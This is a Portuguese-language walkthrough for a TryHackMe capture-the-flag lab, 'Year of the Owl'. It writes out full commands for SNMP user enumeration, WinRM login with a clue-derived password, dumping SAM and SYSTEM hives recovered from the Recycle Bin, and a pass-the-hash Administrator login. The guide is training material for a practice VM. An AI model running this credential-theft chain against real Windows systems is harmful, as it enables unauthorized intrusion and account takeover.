# Year of the Owl

[Abrir a sala no TryHackMe](https://tryhackme.com/room/yearoftheowl)

Esta sala combina enumeração SNMP, uma pista cultural para a senha, WinRM e recuperação de credenciais de backups do Registro do Windows. Substitua `<IP>` pelo endereço da Lab Machine. Uma Kali própria conectada à VPN facilita manter ferramentas e histórico, mas a AttackBox do TryHackMe também serve.

## 1. Enumerar a máquina

```bash
nmap -Pn -sT -sV -p 80,139,443,445,3306,3389,5985,47001 <IP>
sudo nmap -Pn -sU -p 161 --script snmp-info <IP>
snmpwalk -v2c -c openview <IP> 1.3.6.1.4.1.77.1.2.25
```

Se os primeiros testes mostrarem todas as portas filtradas, aguarde a inicialização da VM e repita a enumeração. A porta UDP 161 expõe SNMP com a comunidade `openview`. A lista de usuários revela a conta **Jareth**. A porta 5985 oferece WinRM.

## 2. Interpretar a pista e acessar a conta

O enunciado menciona um *labirinto*. Jareth é o personagem de *Labyrinth*; a protagonista é Sarah. Teste o primeiro nome dela, em minúsculas, como senha da conta encontrada:

```bash
evil-winrm -i <IP> -u Jareth -p '<SENHA_DA_PISTA>'
whoami
Get-Content C:\Users\Jareth\Desktop\user.txt
```

O `whoami` deve confirmar `year-of-the-owl\jareth`.

## 3. Recuperar os backups na Lixeira

Na sessão WinRM, procure arquivos de Registro apagados:

```powershell
Get-ChildItem -Force 'C:\$Recycle.Bin' -Recurse | Where-Object Name -in 'sam.bak','system.bak' | Select-Object FullName,Length
```

Os arquivos `sam.bak` e `system.bak` ficam na subpasta da Lixeira associada ao SID de Jareth. Copie-os para uma pasta acessível pela sessão WinRM. Substitua `<SID>` pelo identificador retornado na busca:

```powershell
Copy-Item 'C:\$Recycle.Bin\<SID>\sam.bak' C:\Users\Jareth\Documents\sam.bak
Copy-Item 'C:\$Recycle.Bin\<SID>\system.bak' C:\Users\Jareth\Documents\system.bak
```

No prompt do Evil-WinRM, `download` usa o caminho relativo à pasta atual:

```text
download sam.bak /tmp/owl-sam.bak
download system.bak /tmp/owl-system.bak
```

Caso a transferência do arquivo `system.bak` seja interrompida, compacte-o na VM e copie o ZIP:

```powershell
Compress-Archive -Path C:\Users\Jareth\Documents\system.bak -DestinationPath C:\Users\Jareth\Documents\system.zip -Force
```

```text
download system.zip /tmp/owl-system.zip
```

Na Kali, extraia o arquivo. Se o próprio ZIP ainda exceder o limite prático da sessão, divida-o em partes menores na VM, baixe cada parte e una-as na ordem antes de extrair.

```bash
unzip -o /tmp/owl-system.zip -d /tmp/owl-registry
```

## 4. Obter acesso de administrador

O hive `SYSTEM` fornece a chave necessária para interpretar o hive `SAM`. Extraia os hashes locais na Kali:

```bash
impacket-secretsdump -sam /tmp/owl-sam.bak -system /tmp/owl-registry/system.bak LOCAL
```

Localize a linha `Administrator:500:...:<HASH_NT>:::`. Use somente o campo NT, imediatamente antes de `:::`. Ele autentica via pass-the-hash no WinRM desta VM:

```bash
evil-winrm -i <IP> -u Administrator -H '<HASH_NT>'
```

Confirme a identidade e leia o arquivo no desktop do administrador:

```powershell
whoami
Get-Content C:\Users\Administrator\Desktop\admin.txt
```

O `whoami` deve mostrar `year-of-the-owl\administrator`.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | User Flag | `THM{Y2I...}` |
| 1 | 2 | Admin Flag | `THM{YWF...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.
